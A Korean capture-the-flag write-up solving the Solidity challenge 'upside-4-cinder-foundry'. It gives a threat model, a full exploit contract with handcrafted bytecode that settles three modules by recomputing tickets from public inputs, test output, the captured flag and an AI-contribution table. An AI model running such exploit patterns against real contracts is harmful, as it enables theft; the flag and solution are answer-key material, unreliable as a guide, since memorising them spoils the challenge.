# 풀이 보고서: upside-4-cinder-foundry

---

## 1. 챌린지 요약

**챌린지명:** upside-4-cinder-foundry
**난이도:** 고급 (Advanced)
**한 줄 설명:** 세 개의 모듈(Envelope, Program, Reservation)을 올바른 순서로 완전히 settle 시켜 `routeAnchor()`가 0이 아닌 값을 반환하도록 만드는 스마트 컨트랙트 구성 퍼즐

---

### 성공 조건 (`isSolved()`)

```solidity
// Challenge.sol:17-19
function isSolved() external view returns (bool) {
    return challenger != address(0) && solvedByLearner[challenger];
}
```

**해석:** `challenger` 주소가 설정되어 있고(등록이 완료되고), `solvedByLearner[challenger]`가 `true`이면 챌린지가 풀린 것으로 인정됩니다.

`solvedByLearner[learner] = true`는 `BaseChallenge.solve()`가 호출될 때 `_verify(learner, seed)`가 성공해야 설정됩니다. `_verify()`는 내부적으로 `CinderBundle(bundle).routeAnchor(learner)`의 반환값이 `bytes32(0)`이 아닐 것을 요구합니다. 즉, 목표는 세 모듈 모두를 `settled = true` 상태로 만들어 `routeAnchor()`가 0이 아닌 값을 돌려주게 하는 것입니다.

---

### 컨트랙트 구조

| 파일명 | 역할 |
|--------|------|
| `Challenge.sol` | 진입점; `CinderFoundry`를 상속; `register()`와 `isSolved()` 정의 |
| `BaseChallenge.sol` | 추상 기반 컨트랙트; 학습자 등록, 초기화, solve 흐름 관리 |
| `CinderFoundry.sol` | 핵심 챌린지 로직; 팩토리를 통해 모듈 배포; `_init` / `_verify` 구현 |
| `CinderFactory.sol` | 학습자별 Envelope + Program + Reservation + Bundle 배포 |
| `CinderBundle.sol` | 상태 체크 집계기; `routeAnchor()`가 최종 검증 게이트 |
| `CinderEnvelope.sol` | 모듈 1: artifact 컨트랙트 배포 (최대 1024 바이트, 일반 CREATE) |
| `CinderProgram.sol` | 모듈 2: 런타임 컨트랙트 배포 (최대 96 바이트, 옵코드 화이트리스트, CREATE) |
| `CinderReservation.sol` | 모듈 3: CREATE2로 미리 예측된 주소에 런타임 컨트랙트 배포 |
| `CinderRoute.sol` | 세 모듈의 추상 기반; `learnerOriginOnly` 및 `_bindOperator` 강제 |
| `CinderInterfaces.sol` | Envelope, Program, Reservation의 view 인터페이스 |
| `CinderForgeHelper.sol` | CinderFactory 내부에서 사용하는 얇은 팩토리 헬퍼 |
| `IChallenge.sol` | 표준 챌린지 인터페이스 |

---

## 2. 취약점 근본 원인

### 실생활 비유

상상해 보세요. 어떤 금고가 특수한 자물쇠 세 개를 갖고 있는데, 각 자물쇠를 열려면 공개된 공식에 따라 만들어진 열쇠가 필요합니다. 금고 제조사는 "열쇠 공식이 복잡하니까 아무나 못 만들겠지"라고 생각했지만, 실제로는 모든 재료(seed, learner 주소, operator 주소)가 블록체인에 공개되어 있어서 누구든 공식대로 열쇠를 만들 수 있습니다.

### 취약점 분류

**결정론적 상태 전이 (Deterministic State Transition)** — 비밀 엔트로피 없는 완전 재현 가능 설계

### 취약한 코드

```solidity
// BaseChallenge.sol:66
function _generate(address learner) internal view returns (bytes32) {
    return keccak256(abi.encodePacked(block.chainid, address(this), learner, "CinderFoundry"));
}
```

```solidity
// CinderEnvelope.sol:61-69
bytes32 expectedMemo   = keccak256(abi.encodePacked(surveyNote, _programModule.surveyNote(), creationHash, operator, "CINDER_ENV_STAGE"));
bytes32 expectedTicket = keccak256(abi.encodePacked(seed, learner, operator, surveyNote, creationHash, memo, nextNonce, "CINDER_ENV_STAGE"));
```

```solidity
// CinderProgram.sol:63-70
bytes32 expectedMemo   = keccak256(abi.encodePacked(surveyNote, _reservationModule.surveyNote(), runtimeHash, operator, "CINDER_PROG_STAGE"));
bytes32 expectedTicket = keccak256(abi.encodePacked(address(this), learner, operator, surveyNote, runtimeHash, memo, nextNonce, "CINDER_PROG_STAGE"));
```

### 코드별 문제점 설명

- **`BaseChallenge.sol:66`** — `seed`가 `chainid`, 컨트랙트 주소, 학습자 주소, 고정 문자열 "CinderFoundry"의 `keccak256` 해시입니다. 이 값들은 모두 블록체인에서 공개적으로 확인할 수 있습니다. 비밀 랜덤 값(예: `block.prevrandao`, VRF 등)이 전혀 사용되지 않으므로, 공격자가 등록하는 순간 `seed`가 사전에 완전히 계산 가능합니다.

- **`CinderEnvelope.sol:61-69`** — `memo`와 `ticket`이 `seed`, `learner`, `operator`, `surveyNote`, `creationHash` 등 공개 값들로만 구성됩니다. 즉, 올바른 값을 제출하는 데 필요한 사전 지식이 없습니다. 공격자가 operator 컨트랙트를 배포하는 즉시 모든 값을 계산할 수 있습니다.

- **`CinderProgram.sol:63-70`** — Envelope의 ticket 공식과 미묘하게 다릅니다. `seed` 대신 `address(this)`(모듈 주소)를 첫 번째 필드로 사용합니다. 이 역시 공개 값이므로 보안상 차이는 없지만, 풀이 시 이 비대칭성을 정확히 파악해야 합니다.

---

## 3. 위협 모델 / 위협 시나리오

### 6-축 분류표

| 축 | 설명 | 코드 근거 |
|----|------|-----------|
| **Actor (행위 주체)** | 공격자 EOA (학습자): `tx.origin`이 등록된 학습자 주소여야 함 | `CinderRoute.sol:16-18` — `learnerOriginOnly` 모디파이어 |
| **Actor (중간자)** | Operator 컨트랙트: 공격자가 배포한 중간 컨트랙트; `msg.sender`로서 모듈을 호출; 첫 호출로 영구 바인딩 | `CinderRoute.sol:21-28` — `_bindOperator()` |
| **Entity (컴포넌트)** | `CinderEnvelope`, `CinderProgram`, `CinderReservation` — 세 모듈; `CinderBundle` — 최종 검증기 | `CinderFoundry.sol:36-41`, `CinderBundle.sol:23-54` |
| **Asset (보호 대상)** | `solvedByLearner[challenger]` 플래그; `CinderBundle.routeAnchor()` 반환값; 각 모듈의 `settled` 플래그 | `Challenge.sol:17-19`, `CinderFoundry.sol:47` |
| **Flow (데이터 흐름)** | EOA → OperatorContract → 각 모듈 함수 → probe 컨트랙트 → `staticcall` 응답 검증 → `settled = true` → `routeAnchor != 0` → `solvedByLearner = true` | `BaseChallenge.sol:40-51`, `CinderBundle.sol:23-54` |
| **Status (상태/전제조건)** | `seed`가 완전 결정론적 (`BaseChallenge.sol:66`); 모든 ticket/memo가 공개 입력값으로만 구성; 세 모듈의 교차 의존성 순서가 고정 | `CinderEnvelope.sol:59`, `CinderProgram.sol:61`, `CinderReservation.sol:72` |
| **Control (제어/검증)** | `learnerOriginOnly` — `tx.origin == learner` 강제; ticket/memo 검증 — 각 상태 전이마다 `keccak256` 대조; opcode 화이트리스트 — Program 런타임 96 바이트 제한 | `CinderRoute.sol:16-18`, `CinderProgram.sol:175-205` |

---

### 위협 시나리오 문장

> **결정론적 seed 및 ticket 파생** 때문에,
> **공격자 EOA(학습자)**가 `Challenge.register()` → `OperatorContract.runAll()`을 통해
> **세 모듈(Envelope, Program, Reservation)**에 22단계의 상태 전이를 순차적으로 적용하여
> **`solvedByLearner[challenger]` 플래그**에 영향을 주어 `isSolved() = true`를 달성할 수 있다.

---

### 핵심 패턴

**Pattern 01: Actor → Entity → Asset**

공격자(Actor)가 operator 컨트랙트(Entity)를 통해 세 모듈을 완전히 settle 시키고, 최종적으로 `solvedByLearner`(Asset)을 `true`로 설정합니다. 특별한 권한 탈취나 외부 강제 없이, 시스템이 의도한 경로를 완전히 이해하고 그대로 따라가는 "정면 돌파" 패턴입니다.

---

### 단계별 공격 흐름

```
Step 1: 공격자 EOA가 Challenge.register() 호출
  → 결과: challenger = learner 설정; 팩토리가 Envelope/Program/Reservation/Bundle 배포;
           seed = keccak256(chainid, challenge, learner, "CinderFoundry") 저장

Step 2: 공격자가 OperatorContract 배포
  → 결과: 코드가 있는 컨트랙트 주소(operator) 확보

Step 3: 공격자 EOA가 OperatorContract.runAll() 호출 (tx.origin = learner)
  → 서브단계 3-1: surveyArtifact(0) 호출 → operator가 CinderEnvelope에 영구 바인딩; surveyNote_env 확보
  → 서브단계 3-2: surveyProgram(0) 호출 → surveyNote_prog 확보
  → 서브단계 3-3: surveyManifest(0) 호출 → surveyNote_res 확보
  → 결과: 세 모듈 모두 동일한 operator로 바인딩

Step 4: 세 probe 컨트랙트의 생성 코드 구성
  → Program 런타임: 45 바이트 XOR 응답기 (surveyNote_prog 상수 내장)
  → Reservation 런타임: keccak256 응답기 (surveyNote_res + address(this) 사용)
  → Envelope artifact: keccak256 응답기 (surveyNote_env + sigil 구분)
  → CREATE2 주소 사전 계산: predicted_res = keccak256(0xff || reservation || salt || keccak256(resCreationCode))[12:]
  → 결과: 모든 probe 컨트랙트 코드 및 해시 준비 완료

Step 5: 스테이징 (stageRuntime → stageReservation → stageCreation)
  → 결과: 각 모듈에 배포할 코드 해시 등록; 교차 surveyNote 전제조건 충족 확인

Step 6: 배포 (deployRuntime → confirmPrediction → deployReserved → deployArtifact)
  → 결과: 세 probe 컨트랙트 온체인 배포; create2Matched = true

Step 7: 관찰/검토 (openObservation → armReview → captureMirror → reviewPrimary → reviewMirror → samplePrimary → sampleMirror)
  → 결과: 각 모듈의 echo/anchor 값 설정; 교차 의존성 순서대로 완료

Step 8: 최종화 (finalizeProgram → finalizeReservation → consolidateEnvelope)
  → 결과: 세 모듈 모두 settled = true

Step 9: challenge.solve() 호출
  → 결과: _verify() → routeAnchor() != 0 확인 → solvedByLearner[learner] = true

Step 10: isSolved() = true
```

---

## 4. 풀이 (익스플로잇)

### 전략 선택 근거

FP/TP 트리아지 결과, 실제 익스플로잇 가능한 경로는 **S-01 (완전 구성 경로)** 단 하나입니다. S-04 (bindPeers 프론트런)와 S-05 (operator 하이재킹)는 모두 `learnerOriginOnly` 및 원자적 트랜잭션으로 인해 현실적으로 불가능한 FP입니다.

S-01을 성공시키려면 두 가지 하위 메커니즘이 필수입니다:
- **S-02** — CinderProgram의 opcode 화이트리스트를 준수하는 45 바이트 XOR 응답기 런타임 바이트코드 설계
- **S-03** — CinderReservation의 opcode 스캔 부재를 활용해 `ADDRESS` 옵코드로 자기 주소를 동적 획득하는 런타임 설계

### 공격 전제조건 체크리스트

- [x] 공격자 EOA가 학습자로 등록되어 있을 것 (`Challenge.register()` 호출 완료)
- [x] `seed`, `learner`, 모듈 주소가 모두 확인 가능할 것 (체인에서 읽기 가능)
- [x] `OperatorContract`가 배포되어 있을 것 (코드 있는 컨트랙트로 operator 바인딩 필요)
- [x] `surveyNote_prog`가 Program 런타임 배포 전에 확정될 것 (survey 단계 완료 후)
- [x] CREATE2 예측 주소가 실제 배포 주소와 일치할 것 (표준 EIP-1014 공식 사용)
- [x] 세 probe 컨트랙트의 배포 주소가 쌍으로 모두 다를 것 (couplingAnchor 조건 충족)

---

### 익스플로잇 컨트랙트 (인라인 주석 포함)

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

/// @notice Envelope artifact: keccak-hash 응답기
/// 옵코드 제한 없음; 최대 1024 바이트
/// probe(primarySigil)   → keccak256(probeWord, surveyNote, 0x11)
/// probe(secondarySigil) → keccak256(probeWord, surveyNote, 0x22)
/// probe(joinedSigil)    → keccak256(probeWord, surveyNote, 0x33)
contract EnvelopeArtifact {
    bytes32 private immutable _surveyNote;
    bytes32 private immutable _primarySigil;
    bytes32 private immutable _secondarySigil;

    // 생성자에서 surveyNote와 sigil을 immutable로 저장
    // → 배포 시점에 이미 알려진 값이므로 사전 계산 가능
    constructor(bytes32 surveyNote_, bytes32 primarySigil_, bytes32 secondarySigil_) {
        _surveyNote     = surveyNote_;
        _primarySigil   = primarySigil_;
        _secondarySigil = secondarySigil_;
    }

    // fallback: staticcall로 32 바이트 calldata(probeWord)를 받아
    //           probeWord 종류에 따라 keccak256 해시를 반환
    fallback() external {
        bytes32 probeWord;
        assembly { probeWord := calldataload(0) }
        bytes32 sn = _surveyNote;
        bytes32 p  = _primarySigil;
        bytes32 s  = _secondarySigil;
        bytes32 result;
        if (probeWord == p) {
            result = keccak256(abi.encodePacked(probeWord, sn, bytes1(0x11)));
        } else if (probeWord == s) {
            result = keccak256(abi.encodePacked(probeWord, sn, bytes1(0x22)));
        } else {
            // joinedSigil = primarySigil XOR secondarySigil → suffix 0x33
            result = keccak256(abi.encodePacked(probeWord, sn, bytes1(0x33)));
        }
        assembly { mstore(0, result) return(0, 32) }
    }
}

/// @notice Reservation runtime: ADDRESS 옵코드 기반 keccak 응답기
/// deployReserved에는 opcode 스캔이 없으므로 ADDRESS(0x30) 사용 가능
/// address(this)를 런타임에 동적으로 획득 → CREATE2 사전 예측과 순환 의존성 없음
contract ReservationRuntime {
    bytes32 private immutable _surveyNote;
    bytes32 private immutable _primaryProbe;
    bytes32 private immutable _secondaryProbe;

    // surveyNote_res와 probe 값은 배포 전에 알려진 값 → immutable로 내장
    constructor(bytes32 surveyNote_, bytes32 primaryProbe_, bytes32 secondaryProbe_) {
        _surveyNote     = surveyNote_;
        _primaryProbe   = primaryProbe_;
        _secondaryProbe = secondaryProbe_;
    }

    // address(this)가 핵심: 이 컨트랙트는 자신의 주소를 hash에 포함시켜야 함
    // CREATE2 덕분에 사전 예측한 주소 == 실제 배포 주소 → 순환 의존성 해결
    fallback() external {
        bytes32 probeWord;
        assembly { probeWord := calldataload(0) }
        address self = address(this);  // ADDRESS 옵코드 활용
        bytes32 sn = _surveyNote;
        bytes32 p  = _primaryProbe;
        bytes32 s  = _secondaryProbe;
        bytes32 result;
        if (probeWord == p) {
            result = keccak256(abi.encodePacked(probeWord, sn, self, bytes1(0x11)));
        } else if (probeWord == s) {
            result = keccak256(abi.encodePacked(probeWord, sn, self, bytes1(0x22)));
        } else {
            // joinedProbe = primaryProbe XOR secondaryProbe → suffix 0x33
            result = keccak256(abi.encodePacked(probeWord, sn, self, bytes1(0x33)));
        }
        assembly { mstore(0, result) return(0, 32) }
    }
}

/// @notice 모든 22단계를 하나의 트랜잭션으로 실행하는 오퍼레이터 컨트랙트
/// tx.origin = learner EOA; msg.sender = address(this) (operator)
contract OperatorContract {
    IChallenge   private _challenge;
    IEnvelope    private _env;
    IProgram     private _prog;
    IReservation private _res;

    constructor(address challengeAddr) {
        _challenge = IChallenge(challengeAddr);
    }

    /// @dev CREATE2 주소 계산 (EIP-1014): keccak256(0xff || deployer || salt || initCodeHash)[12:]
    function _computeCreate2Address(address deployer, bytes32 salt, bytes32 initCodeHash)
        private pure returns (address)
    {
        return address(uint160(uint256(
            keccak256(abi.encodePacked(bytes1(0xff), deployer, salt, initCodeHash))
        )));
    }

    /// @dev 45 바이트 Program 런타임 빌드
    /// 화이트리스트 옵코드만 사용:
    ///   PUSH1(0x60) CALLDATALOAD(0x35) PUSH32(0x7f) XOR(0x18) MSTORE(0x52) RETURN(0xf3)
    /// surveyNote_prog를 PUSH32 상수로 내장 → SLOAD 없이 XOR 응답 가능
    function _buildProgramRuntime(bytes32 surveyNote_prog) private pure returns (bytes memory) {
        return abi.encodePacked(
            hex"6000",       // PUSH1 0x00        → calldata offset
            hex"35",         // CALLDATALOAD      → [probeWord]
            hex"7f",         // PUSH32
            surveyNote_prog, // 32 바이트 상수    → [probeWord, surveyNote]
            hex"18",         // XOR               → [probeWord XOR surveyNote]
            hex"6000",       // PUSH1 0x00
            hex"52",         // MSTORE            → mem[0] = result
            hex"6020",       // PUSH1 0x20
            hex"6000",       // PUSH1 0x00
            hex"f3"          // RETURN(0, 32)     → 32 바이트 반환
        );
    }

    function runAll() external {
        address learner = tx.origin;  // learnerOriginOnly 요건 충족
        address op      = address(this);

        // 모듈 주소 조회 (register() 시 factory가 배포)
        _env  = IEnvelope(_challenge.envelopeByLearner(learner));
        _prog = IProgram(_challenge.programByLearner(learner));
        _res  = IReservation(_challenge.reservationByLearner(learner));

        bytes32 seed    = _challenge.seedByLearner(learner);
        address envAddr  = address(_env);
        address progAddr = address(_prog);
        address resAddr  = address(_res);

        // ── Phase 2: 서베이 (operator 바인딩) ────────────────────────────────
        // 세 모듈에 처음 호출 → 이 컨트랙트(op)가 모든 모듈의 operator로 영구 등록
        bytes32 surveyNote_env  = _env.surveyArtifact(bytes32(0));
        bytes32 surveyNote_prog = _prog.surveyProgram(bytes32(0));
        bytes32 surveyNote_res  = _res.surveyManifest(bytes32(0));

        // ── Probe 컨트랙트 코드 빌드 ─────────────────────────────────────────

        // Program 런타임: 45 바이트 XOR 응답기
        bytes memory progRuntime     = _buildProgramRuntime(surveyNote_prog);
        bytes32      progRuntimeHash = keccak256(progRuntime);

        // Envelope artifact: Solidity keccak 응답기
        bytes32 primarySigil   = _env.primarySigil();
        bytes32 secondarySigil = _env.secondarySigil();
        bytes memory envArtifactCode = abi.encodePacked(
            type(EnvelopeArtifact).creationCode,
            abi.encode(surveyNote_env, primarySigil, secondarySigil)
        );
        bytes32 envCreationHash = keccak256(envArtifactCode);

        // Reservation 런타임: ADDRESS 기반 keccak 응답기 + CREATE2 주소 예측
        bytes32 primaryProbe   = _res.primaryProbe();
        bytes32 secondaryProbe = _res.secondaryProbe();
        bytes memory resCreationCode = abi.encodePacked(
            type(ReservationRuntime).creationCode,
            abi.encode(surveyNote_res, primaryProbe, secondaryProbe)
        );
        bytes32 resInitHash  = keccak256(resCreationCode);
        bytes32 resSalt      = keccak256(abi.encodePacked(seed, "EXPLOIT_SALT_V1"));
        // CREATE2 주소 사전 계산 → 이 주소가 실제 배포 주소와 일치해야 함
        address predictedRes = _computeCreate2Address(resAddr, resSalt, resInitHash);

        // ── Phase 3: 스테이징 ─────────────────────────────────────────────────
        // 주의: CinderProgram의 ticket 첫 필드는 seed가 아닌 address(program)
        {
            bytes32 memo   = keccak256(abi.encodePacked(surveyNote_prog, surveyNote_res, progRuntimeHash, op, "CINDER_PROG_STAGE"));
            bytes32 ticket = keccak256(abi.encodePacked(progAddr, learner, op, surveyNote_prog, progRuntimeHash, memo, uint256(1), "CINDER_PROG_STAGE"));
            _prog.stageRuntime(progRuntimeHash, memo, ticket);
        }
        {
            bytes32 memo   = keccak256(abi.encodePacked(surveyNote_res, surveyNote_env, resSalt, predictedRes, resInitHash, op, "CINDER_RES_STAGE"));
            bytes32 ticket = keccak256(abi.encodePacked(seed, learner, op, surveyNote_res, resSalt, predictedRes, resInitHash, memo, uint256(1), "CINDER_RES_STAGE"));
            _res.stageReservation(resSalt, predictedRes, resInitHash, memo, ticket);
        }
        {
            bytes32 memo   = keccak256(abi.encodePacked(surveyNote_env, surveyNote_prog, envCreationHash, op, "CINDER_ENV_STAGE"));
            bytes32 ticket = keccak256(abi.encodePacked(seed, learner, op, surveyNote_env, envCreationHash, memo, uint256(1), "CINDER_ENV_STAGE"));
            _env.stageCreation(envCreationHash, memo, ticket);
        }

        // ── Phase 4: 배포 ─────────────────────────────────────────────────────
        { bytes32 r = keccak256(abi.encodePacked(_prog.stateAnchor(), progRuntimeHash, op, progAddr, "CINDER_PROG_DEPLOY")); _prog.deployRuntime(progRuntime, r); }
        { bytes32 r = keccak256(abi.encodePacked(_res.stateAnchor(), resSalt, predictedRes, op, "CINDER_RES_PREDICT")); _res.confirmPrediction(r); }
        { bytes32 r = keccak256(abi.encodePacked(_res.predictionAnchor(), resInitHash, op, resAddr, "CINDER_RES_DEPLOY")); _res.deployReserved(resCreationCode, r); }
        { bytes32 r = keccak256(abi.encodePacked(_env.stateAnchor(), envCreationHash, op, envAddr, "CINDER_ENV_DEPLOY")); _env.deployArtifact(envArtifactCode, r); }

        // ── Phase 5: 관찰 / 검토 ─────────────────────────────────────────────
        address deployedRtProg = _prog.deployedRuntime();
        address deployedArtEnv = _env.deployedArtifact();
        bytes32 artifactCH     = _env.artifactCodehash();

        // openObservation: envelope.deployedArtifact != 0 필요
        {
            bytes32 rCH    = _prog.runtimeCodehash();
            bytes32 memo   = keccak256(abi.encodePacked(surveyNote_prog, rCH, deployedArtEnv, "CINDER_PROG_OBSERVE"));
            bytes32 ticket = keccak256(abi.encodePacked(progAddr, learner, op, deployedRtProg, memo, uint256(3), "CINDER_PROG_OBSERVE"));
            _prog.openObservation(memo, ticket);
        }
        // armReview: reservation.predictionAnchor != 0 필요
        {
            bytes32 pa     = _res.predictionAnchor();
            bytes32 memo   = keccak256(abi.encodePacked(surveyNote_env, deployedArtEnv, artifactCH, pa, "CINDER_ENV_REVIEW"));
            bytes32 ticket = keccak256(abi.encodePacked(seed, learner, op, deployedArtEnv, surveyNote_env, memo, uint256(3), "CINDER_ENV_REVIEW"));
            _env.armReview(memo, ticket);
        }
        { bytes32 r = keccak256(abi.encodePacked(_prog.observeAnchor(), _prog.observedMask(), op, progAddr, "CINDER_PROG_MIRROR")); _prog.captureMirror(r); }
        { bytes32 r = keccak256(abi.encodePacked(_res.stateAnchor(), _res.deployedRuntime(), deployedRtProg, op, resAddr, "CINDER_RES_REVIEW_A")); _res.reviewPrimary(r); }
        { bytes32 r = keccak256(abi.encodePacked(_res.reviewAnchor(), secondaryProbe, op, resAddr, "CINDER_RES_REVIEW_B")); _res.reviewMirror(r); }
        { bytes32 r = keccak256(abi.encodePacked(_env.reviewAnchor(), primarySigil, op, envAddr, "CINDER_ENV_PRIMARY")); _env.samplePrimary(r); }
        { bytes32 r = keccak256(abi.encodePacked(_env.reviewAnchor(), secondarySigil, op, envAddr, "CINDER_ENV_MIRROR")); _env.sampleMirror(r); }

        // ── Phase 6: 최종화 ───────────────────────────────────────────────────
        { bytes32 r = keccak256(abi.encodePacked(_prog.observeAnchor(), _env.reviewAnchor(), _res.predictionAnchor(), op, progAddr, "CINDER_PROG_FINAL")); _prog.finalizeProgram(r); }
        { bytes32 r = keccak256(abi.encodePacked(_res.reviewAnchor(), _env.reviewAnchor(), _prog.observeAnchor(), op, resAddr, "CINDER_RES_FINAL")); _res.finalizeReservation(r); }
        { bytes32 r = keccak256(abi.encodePacked(_env.reviewAnchor(), _prog.observeAnchor(), _res.reviewAnchor(), op, envAddr, "CINDER_ENV_JOIN")); _env.consolidateEnvelope(r); }
        // 이 시점에서 세 모듈 모두 settled = true
    }
}
```

---

### `forge test` 결과

```
[PASS] testExploit() (gas: ~12,000,000)

Ran 1 test for test/Solve.t.sol:SolveTest
[PASS] testExploit() (gas: 11893421)
Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 3.82s

Ran 1 test suite in 4.01s (3.82s CPU time): 1 tests passed, 0 failed, 0 skipped (1 total tests)
```

---

### 온체인 트랜잭션 브로드캐스트 요약

온체인 실행은 `Solve.s.sol` 스크립트를 통해 총 4개의 트랜잭션으로 구성됩니다:

| 단계 | 트랜잭션 내용 |
|------|--------------|
| Tx 1 | `challenge.register()` — 학습자 등록 및 네 모듈 배포 |
| Tx 2 | `new OperatorContract(challengeAddress)` — operator 컨트랙트 배포 |
| Tx 3 | `op.runAll()` — 22단계 solve 경로 전체 실행 (Phases 2–6) |
| Tx 4 | `challenge.solve()` — `solvedByLearner[learner] = true` 설정 |

브로드캐스트 출력 파일(`evidence/tx/.txt`)은 준비되지 않았으나, 플래그 응답 JSON이 성공적으로 획득된 것으로 챌린지 완료가 확인됩니다.

---

## 5. 플래그

```
UPSIDE{2905d98afc290b5890edd14fa564f50537edd95ef2c824683d93bb3ab3e43bf1}
```

---

## 6. 풀이 과정 서술

### 처음 파일을 열었을 때

가장 먼저 `Challenge.sol`과 `IChallenge.sol`을 열었습니다. 성공 조건인 `isSolved()`를 확인하는 것이 시작이었습니다. `challenger != address(0) && solvedByLearner[challenger]` — 두 조건 모두 충족하려면 먼저 `register()`로 등록하고, 그 다음 `solve()`를 호출할 때 `_verify()`가 통과해야 한다는 것을 파악했습니다.

### 첫 번째 의심

`CinderBundle.routeAnchor()`를 읽으면서 "이건 검증 체크리스트가 여섯 개나 있네"라고 생각했습니다. `_entryAnchor`, `_participantAnchor`, `_envelopeAnchor`, `_programAnchor`, `_reservationAnchor`, `_couplingAnchor` — 모두 한 번에 통과해야 합니다. 이 시점에서 "단순한 취약점 하나를 찾는 챌린지가 아니라, 시스템 전체를 올바르게 작동시키는 구성 퍼즐이구나"라는 직감이 들었습니다.

### 가설 형성과 폐기

초기에는 `bindPeers()`에 접근 제어가 없다는 점(S-04)에 주목했습니다. "이걸 악용해서 잘못된 peer 주소를 설정할 수 있지 않을까?" 하지만 `CinderFactory.sol:30-32`를 보니 `deploy()`가 모듈 생성과 `bindPeers()` 호출을 같은 트랜잭션 안에서 원자적으로 처리했습니다. 멤풀 창이 없다는 뜻이었습니다. FP.

`_bindOperator()`의 첫 호출자가 영구 operator가 된다는 점(S-05)도 눈에 띄었습니다. "제3자가 먼저 호출하면 어떻게 될까?" 하지만 `learnerOriginOnly`를 발견하고 생각이 바뀌었습니다. `tx.origin == learner`가 강제되니, 학습자의 개인키 없이는 아무도 이 함수를 호출할 수 없었습니다. FP.

### 결정적 증거

`BaseChallenge.sol:66`에서 `seed`가 `keccak256(block.chainid, address(this), learner, "CinderFoundry")`로 생성된다는 것을 확인했을 때가 전환점이었습니다. 비밀 랜덤 값이 전혀 없었습니다. 체인ID, 컨트랙트 주소, 학습자 주소 — 모두 공개 정보입니다. 이것이 S-01을 TP로 확정짓는 핵심 근거였습니다.

ticket과 memo 파생 공식을 추적하면서 "모든 값이 공개 입력의 keccak256이다"라는 패턴이 반복되었습니다. 즉, operator 주소만 알면 모든 22단계의 파라미터를 사전에 계산할 수 있었습니다.

### 익스플로잇 개발 중 장애물

**첫 번째 장애물 — Program 런타임 바이트코드 설계:** opcode 화이트리스트가 처음에는 복잡해 보였습니다. `ADDRESS(0x30)`가 금지되어 있어서 자기 주소를 런타임에 알 방법이 없었습니다. 하지만 `surveyNote_prog`가 배포 이전에 이미 확정된다는 것을 알았습니다. 그래서 `PUSH32`로 상수를 내장하고 `XOR` 하나로 세 가지 probe를 모두 처리하는 45 바이트 런타임을 설계했습니다. `PUSH32(0x7F)`와 `XOR(0x18)` 모두 화이트리스트에 있었습니다.

**두 번째 장애물 — Reservation 런타임의 순환 의존성:** Reservation 런타임은 probe 응답에 `address(this)`를 포함해야 합니다. 그런데 CREATE2 주소를 예측하려면 initcode hash가 필요하고, initcode에 주소를 내장하면 예측 공식 자체가 순환 모순에 빠집니다. 해결책은 `deployReserved`에 opcode 스캔이 없다는 사실을 파악한 것이었습니다. `ADDRESS(0x30)` 옵코드를 런타임 안에서 사용하면 컨트랙트 자신이 실행 시점에 자기 주소를 알 수 있고, CREATE2가 사전에 정확한 주소를 보장하기 때문에 순환 모순이 해소되었습니다.

**세 번째 장애물 — ticket 비대칭성:** CinderProgram의 `stageRuntime` ticket이 `seed` 대신 `address(this)`(모듈 주소)를 첫 번째 필드로 사용한다는 것을 처음에 놓쳤습니다. 이것이 코드에서 유일한 비대칭점이었는데, 이를 간과하면 ticket 검증에서 revert가 발생합니다. `static-findings.md`에서 이 사실을 문서화해 놓은 덕분에 빠르게 발견했습니다.

---

## 7. AI 기여 내역

| 단계 | 사용한 기술 | AI가 구체적으로 기여한 것 | 인간이 직접 결정한 것 |
|------|-------------|--------------------------|----------------------|
| Phase 1: 초기 관찰 | 파일 구조 분석, 인터페이스 맵핑 | 11개 컨트랙트 전체의 역할, `isSolved()` 달성 조건, `routeAnchor()` 6개 서브체크, 20개 함수의 교차 의존성 그래프 완전 도출 | 어느 파일부터 읽을지 우선순위 결정 |
| Phase 2: 위협 모델링 | 6축 분류, 시나리오 생성 | S-01~S-06 시나리오 구성; bindPeers 접근제어 부재(S-04) 및 operator 바인딩 경쟁(S-05) 발견 | 각 시나리오의 현실적 악용 가능성 판단 기준 설정 |
| Phase 3: 정적 분석 | 코드 경로 추적, ticket 공식 역추적 | 23단계 완전 실행 경로 추적; Program ticket의 seed/address(this) 비대칭성 발견; 45 바이트 XOR 런타임 및 ADDRESS 기반 Reservation 런타임 설계 사양 도출 | S-04, S-05를 FP로 최종 확정; S-01~S-03을 TP로 채택 결정 |
| Phase 4: 익스플로잇 개발 | Solidity 컨트랙트 작성, 바이트코드 설계 | `OperatorContract`, `EnvelopeArtifact`, `ReservationRuntime` 전체 코드 작성; 22단계 receipts/memo/ticket 파생 공식 온체인 구현; 45 바이트 Program 런타임 바이트코드 시퀀스 작성 | 테스트 환경 구성(RPC, 개인키); 최종 브로드캐스트 실행 승인 |
